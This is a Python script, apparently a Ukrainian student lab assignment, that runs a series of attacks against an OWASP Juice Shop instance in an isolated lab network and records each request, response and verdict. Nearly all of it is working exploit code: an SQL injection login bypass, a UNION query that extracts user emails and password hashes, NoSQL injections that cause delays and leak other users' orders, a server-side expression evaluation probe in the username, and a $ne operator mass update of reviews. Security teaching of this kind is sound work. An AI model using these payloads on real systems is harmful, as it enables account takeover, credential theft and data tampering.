#!/usr/bin/env python3
# Навчальні атаки РГР (варіант 7, OWASP Juice Shop). Запускається ЛИШЕ всередині
# ізольованої мережі labnet (internal: true) проти навчального стенда.
# Використання: python3 attacks.py <каталог_результатів>
# Для кожної атаки пишемо файл із сирим запитом і відповіддю (пара «запит — відповідь»)
# та підсумок verdict.json: EXPLOITED / BLOCKED / ERROR.
import http.client
import re
import json
import os
import sys
import time
import urllib.parse
import datetime

BASE = os.environ.get('TARGET', 'http://target:3000')
OUT = sys.argv[1]
os.makedirs(OUT, exist_ok=True)
U = urllib.parse.urlsplit(BASE)
EMAIL = 'rgr.student@example.com'
PASSWORD = 'RgrLab#2026'
verdicts = {}


def send(method, path, body=None, headers=None):
    conn = http.client.HTTPConnection(U.hostname, U.port, timeout=60)
    h = {'User-Agent': 'rgr-lab-tester', 'Accept': 'application/json, text/html'}
    h.update(headers or {})
    data = None
    if body is not None:
        data = (body if isinstance(body, str) else json.dumps(body)).encode()
        h.setdefault('Content-Type', 'application/json')
        h['Content-Length'] = str(len(data))
    t0 = time.time()
    conn.request(method, path, body=data, headers=h)
    r = conn.getresponse()
    raw = r.read()
    elapsed = time.time() - t0
    conn.close()
    return {'method': method, 'path': path, 'req_headers': h, 'req_body': data,
            'status': r.status, 'reason': r.reason, 'resp_headers': r.getheaders(),
            'resp_body': raw, 'elapsed': elapsed}


def save(name, title, exchanges, verdict, note):
    lines = [f'=== {title} ===', f'Час (UTC): {datetime.datetime.now(datetime.timezone.utc).strftime('%Y-%m-%dT%H:%M:%S')}Z',
             f'Цільовий стенд: {BASE}', f'Вердикт: {verdict}', f'Пояснення: {note}', '']
    for i, x in enumerate(exchanges, 1):
        lines.append(f'--- Пара {i}: {x["method"]} {x["path"]}')
        lines.append(f'>>> REQUEST {x["method"]} {x["path"]} HTTP/1.1')
        lines.append(f'Host: {U.hostname}:{U.port}')
        for k, v in x['req_headers'].items():
            lines.append(f'{k}: {v}')
        if x['req_body']:
            lines.append('')
            lines.append(x['req_body'].decode('utf-8', 'replace'))
        lines.append('')
        lines.append(f'<<< RESPONSE HTTP/1.1 {x["status"]} {x["reason"]}')
        for k, v in x['resp_headers']:
            lines.append(f'{k}: {v}')
        lines.append(f'(затримка: {x["elapsed"]:.3f} с)')
        lines.append('')
        body = x['resp_body'].decode('utf-8', 'replace')
        lines.append(body[:4000] + (' …[обрізано]' if len(body) > 4000 else ''))
        lines.append('')
    with open(os.path.join(OUT, f'{name}.txt'), 'w', encoding='utf-8') as f:
        f.write('\n'.join(lines))
    verdicts[name] = {'verdict': verdict, 'note': note}


def jbody(x):
    try:
        return json.loads(x['resp_body'].decode('utf-8', 'replace'))
    except Exception:
        return None


# --- Підготовка: навчальний користувач (не адміністратор) ---
reg = send('POST', '/api/Users', {'email': EMAIL, 'password': PASSWORD, 'passwordRepeat': PASSWORD,
                                  'securityQuestion': {'id': 1}, 'securityAnswer': 'lab'})
login = send('POST', '/rest/user/login', {'email': EMAIL, 'password': PASSWORD})
token = (jbody(login) or {}).get('authentication', {}).get('token')
AUTH = {'Authorization': f'Bearer {token}', 'Cookie': f'token={token}'}
prep = [reg, login]

# --- Контрольні запити (очікувана поведінка) ---
ctl = send('POST', '/rest/user/login', {'email': EMAIL, 'password': 'wrong-password'})
save('00-control-login-wrong-password', 'Контроль: вхід з хибним паролем', [ctl], 'CONTROL',
     'Звичайна відмова входу: 401 (для порівняння з V1).')

# V1: обхід входу через поле email (SQL-ін'єкція, CWE-89)
x1 = send('POST', '/rest/user/login', {'email': "' OR 1=1--", 'password': 'x'})
j1 = jbody(x1) or {}
ok1 = x1['status'] == 200 and 'authentication' in j1
save('V1-login-bypass', 'V1: обхід входу через поле email, POST /rest/user/login', [x1],
     'EXPLOITED' if ok1 else 'BLOCKED',
     f'Отримано токен для {j1.get("authentication", {}).get("umail")}' if ok1 else f'Статус {x1["status"]}')

# V2: UNION-витяг облікових записів через пошук (SQL-ін'єкція, CWE-89)
union = "qwert')) UNION SELECT id, email, password, '4', '5', '6', '7', '8', '9', '10' FROM Users--"
x2 = send('GET', '/rest/products/search?q=' + urllib.parse.quote(union, safe=''))
ok2 = x2['status'] == 200 and b'admin@juice-sh.op' in x2['resp_body']
x2c = send('GET', '/rest/products/search?q=apple')
save('V2-union-search', 'V2: UNION-витяг облікових записів, GET /rest/products/search', [x2c, x2],
     'EXPLOITED' if ok2 else 'BLOCKED',
     'У відповіді товарів з\'явилися email і хеші паролів користувачів' if ok2 else f'Статус {x2["status"]}, записів користувачів немає')

# V3: затримка від sleep() у $where (NoSQL-ін'єкція, CWE-943)
x3c = send('GET', '/rest/products/1/reviews')
x3 = send('GET', '/rest/products/sleep(2000)/reviews')
ok3 = x3['status'] == 200 and x3['elapsed'] >= 1.9
save('V3-nosql-sleep', 'V3: затримка sleep(2000) у $where, GET /rest/products/:id/reviews', [x3c, x3],
     'EXPLOITED' if ok3 else 'BLOCKED',
     f'Відповідь із затримкою {x3["elapsed"]:.2f} с' if ok3 else f'Затримки немає ({x3["elapsed"]:.2f} с, статус {x3["status"]})')

# V4: витік чужих замовлень через $where (NoSQL-ін'єкція, CWE-943)
x4c = send('GET', '/rest/track-order/0')
x4 = send('GET', '/rest/track-order/' + urllib.parse.quote("' || true || '", safe=''))
d4 = (jbody(x4) or {}).get('data') or []
ok4 = x4['status'] == 200 and len(d4) > 1
save('V4-track-order-leak', 'V4: витік замовлень, GET /rest/track-order/:id', [x4c, x4],
     'EXPLOITED' if ok4 else 'BLOCKED',
     f'Повернуто {len(d4)} замовлень інших користувачів' if ok4 else f'Повернуто {len(d4)} запис(ів), статус {x4["status"]}')

# V5: виконання виразу #{...} в імені користувача (SSTI / eval, CWE-95)
x5a = send('POST', '/profile', {'username': '#{7*7}'}, AUTH)
# браузер після POST отримує оновлений cookie token з новим іменем користувача
new_cookie = [v.split(';')[0] for k, v in x5a['resp_headers'] if k.lower() == 'set-cookie' and v.startswith('token=')]
new_token = new_cookie[0][len('token='):] if new_cookie else token
x5b = send('GET', '/profile', None, {'Authorization': f'Bearer {new_token}', 'Cookie': f'token={new_token}'})
# ім'я виводиться в <p ...>{username}</p> (views/userProfile.pug)
shown = re.search(rb'text-align: center;[^>]*>([^<]*)</p>', x5b['resp_body'])
shown_val = shown.group(1).decode() if shown else None
ok5 = x5b['status'] == 200 and shown_val == '49'
save('V5-username-eval', 'V5: вираз #{7*7} в імені користувача, POST /profile -> GET /profile', [x5a, x5b],
     'EXPLOITED' if ok5 else 'BLOCKED',
     f'У профілі виведено «{shown_val}»: вираз 7*7 виконано на сервері' if ok5 else f'У профілі виведено «{shown_val}»: вираз не виконано')

# V6: оператор $ne у PATCH /rest/products/reviews зі зміною кількох відгуків (NoSQL-ін'єкція)
rv = send('GET', '/rest/products/1/reviews')
rid = ((jbody(rv) or {}).get('data') or [{}])[0].get('_id')
x6c = send('PATCH', '/rest/products/reviews', {'id': rid, 'message': 'RGR-lab-control'}, AUTH)
x6 = send('PATCH', '/rest/products/reviews', {'id': {'$ne': -1}, 'message': 'RGR-lab-attack'}, AUTH)
mod6 = (jbody(x6) or {}).get('modified')
ok6 = x6['status'] == 200 and isinstance(mod6, int) and mod6 > 1
save('V6-ne-mass-update', 'V6: {"id":{"$ne":-1}} у PATCH /rest/products/reviews', [x6c, x6],
     'EXPLOITED' if ok6 else 'BLOCKED',
     f'Змінено {mod6} відгуків одним запитом' if ok6 else f'Змінено {mod6}, статус {x6["status"]}')

with open(os.path.join(OUT, 'verdict.json'), 'w', encoding='utf-8') as f:
    json.dump({'target': BASE, 'results': verdicts}, f, ensure_ascii=False, indent=2)
for k, v in verdicts.items():
    print(f'{k:32s} {v["verdict"]:10s} {v["note"]}')
